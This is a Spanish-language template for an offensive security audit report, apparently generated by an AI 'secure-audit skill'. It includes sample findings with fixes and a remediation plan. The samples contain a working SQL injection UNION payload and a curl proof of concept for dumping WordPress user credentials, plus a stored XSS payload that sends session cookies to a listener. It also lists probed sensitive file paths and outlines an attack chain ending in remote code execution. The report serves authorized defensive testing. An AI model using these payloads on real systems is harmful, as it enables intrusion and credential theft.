# Informe Modo Hacker (Ofensivo) — `<PROYECTO>`

**Fecha**: `<YYYY-MM-DD>`
**Operador**: secure-audit skill modo hacker
**Scope autorizado**: `<dominios/IPs declarados>`
**Ventana temporal**: `<inicio - fin>`
**ROE firmadas**: ✅

---

## ⚠️ AVISO

Este informe documenta **vulnerabilidades reales explotadas** en el entorno autorizado por el usuario. La información aquí contenida puede usarse para reproducir los ataques.

**Distribución**: solo equipo técnico y dirección. NO publicar.

---

## Resumen ejecutivo (sin tecnicismos)

> Para dirección. 5 líneas máximo. Qué se encontró, qué hubiera pasado si fuera un ataque real, qué urge arreglar.

**Vulnerabilidades demostradas**: `<N total>` (`<X críticas, Y altas, Z medias>`)
**Daño potencial estimado**: `<descripción en lenguaje claro: "robar BD completa de usuarios", "ejecutar código en servidor", etc.>`
**Tiempo de un atacante real**: estimado `<N minutos/horas>` para llegar al mismo punto

---

## Metodología

### Fase A — Reconocimiento (passive)
- Inventario superficie de ataque: ✅ realizado
- Git history hunting: ✅ realizado
- Dependency CVE lookup: ✅ realizado

### Fase B — Análisis adversarial estático
- Auth bypass mapping: ✅
- IDOR mapping: ✅
- Upload chain analysis: ✅
- SQLi candidates: ✅
- SSRF surface: ✅
- Deserialization gadgets: ✅

### Fase C — Explotación activa
- Endpoints probados: `<lista>`
- Total requests enviadas: `<N>`
- Tiempo total: `<X>` minutos

### Fase D — Limpieza
- Archivos test creados y eliminados: ✅
- Tablas test creadas y eliminadas: ✅
- Listeners cerrados: ✅
- Estado del entorno: restaurado

---

## Vulnerabilidades demostradas

### 🔴 HACK-001: SQL Injection en `/api/products?cat=`

**Severidad**: Crítica
**Endpoint**: `https://localhost:8080/api/products?cat=...`
**Tipo**: SQLi por concatenación, error-based + time-based confirmado

**Payload usado**:
```
?cat=' UNION SELECT username,password,email,id,'x','x','x' FROM wp_users-- 
```

**Resultado**:
- HTTP 200 OK
- Respuesta: 47 registros devueltos (esperado: 0 para cat='')
- Datos extraídos (primeros 5 chars enmascarados): `admin / $P$Bx... / fra*** @ ...`
- **Confirmado**: tabla `wp_users` accesible vía esta inyección

**PoC completo**:
```bash
curl "http://localhost:8080/api/products?cat=' UNION SELECT username,password,email,id,'x','x','x' FROM wp_users-- "
```

**Impacto real**:
- Lectura completa BD (todas las tablas)
- Posible escalada a RCE vía `INTO OUTFILE` si `FILE` permission
- Compromiso total de cuentas usuario

**Control violado**: ISO 27001 A.8.27, A.8.28 | OWASP A03:2021 | RGPD Art. 32

**Fix**:
```php
// src/api/products.php:42
// ANTES
$stmt = $pdo->query("SELECT * FROM products WHERE category = '" . $_GET['cat'] . "'");

// DESPUÉS
$stmt = $pdo->prepare("SELECT * FROM products WHERE category = ?");
$stmt->execute([$_GET['cat']]);
```

**Verificación post-fix**:
- Re-ejecutar mismo payload → debe devolver 0 registros o error 400
- Re-ejecutar test con `' OR 1=1-- ` → debe devolver 0 registros

---

### 🔴 HACK-002: Path traversal en download endpoint

(mismo formato)

---

### 🟠 HACK-003: XSS almacenado en formulario contacto

**Severidad**: Alta
**Payload usado**: `<img src=x onerror="fetch('//127.0.0.1:9999/x?c='+document.cookie)">`
**Resultado**: Listener interno recibió cookies de sesión
**Impacto**: secuestro sesión admin si admin ve el mensaje
**Fix**: `htmlspecialchars($mensaje, ENT_QUOTES|ENT_HTML5, 'UTF-8')` antes de mostrar

---

## Vulnerabilidades sospechadas (no probadas activamente)

### POS-001: Posible deserialization en `<archivo:línea>`
- Detectada en análisis estático
- No se intentó explotar porque requeriría payload muy específico de framework
- **Recomendación**: revisar manualmente, considerar pentest profesional

---

## Recopilación de información sensible expuesta

Durante el reconocimiento se encontró expuesto vía HTTP:
- `/wp-config.php.bak` → 403 (correcto)
- `/.env.old` → 200 (CRÍTICO — contenido enmascarado)
- `/composer.json` → 200 (info disclosure menor)
- `/.git/HEAD` → 403 (correcto)
- `/phpinfo.php` → 404 (correcto, no existe)

---

## Headers de seguridad — estado real

| Header | Presente | Valor |
|---|---|---|
| `Strict-Transport-Security` | ❌ | — |
| `Content-Security-Policy` | ⚠️ | `default-src 'unsafe-inline'` (débil) |
| `X-Content-Type-Options` | ✅ | `nosniff` |
| `X-Frame-Options` | ❌ | — |
| `Referrer-Policy` | ❌ | — |

---

## ¿Qué hubiera pasado si esto fuera un ataque real?

**Cadena de ataque más probable**:
1. Atacante encuentra `/api/products` con SQLi vía dorking Google
2. Extrae tabla `wp_users` completa (15 minutos)
3. Crackea password admin offline (BCRYPT cost 8 → minutos con GPU)
4. Loguea en `/wp-admin` (sin MFA → entra directo)
5. Sube plugin malicioso → RCE en servidor
6. Lateraliza a base de datos completa de usuarios
7. **Brecha de PII → notificación obligatoria a AEPD en 72h, multas hasta 4% facturación anual**

**Tiempo total estimado para atacante competente**: 1-3 horas
**Tiempo para script kiddie con sqlmap**: 15-30 minutos

---

## Plan de remediación priorizado

| # | Vuln | Fix | Esfuerzo | Bloqueante release |
|---|---|---|---|---|
| 1 | HACK-001 SQLi | Prepared statements | S | ✅ |
| 2 | HACK-002 Traversal | `basename()` + whitelist | S | ✅ |
| 3 | HACK-003 XSS | `htmlspecialchars` | S | ✅ |
| 4 | Headers HTTP | `.htaccess` + CSP estricta | M | ⚠️ |
| 5 | Sin MFA admin | Plugin 2FA WP | M | ⚠️ |

---

## Logs y trazabilidad

- Archivo: `audits/<fecha>/hacker-trace.log`
- Total requests: `<N>`
- Endpoints probados: `<lista>`
- IPs origen: `<localhost>`

---

## Limitaciones de esta auditoría

- No se probó:
  - Race conditions (requiere multi-thread sostenido)
  - Brute force serio (sería DoS)
  - Privilege escalation en SO
  - Fuzzing exhaustivo
- Pentest profesional externo sigue siendo recomendable para nivel Alto / certificación

---

**Firma del operador**: secure-audit skill v1.0
**Fecha cierre**: `<YYYY-MM-DD HH:MM>`
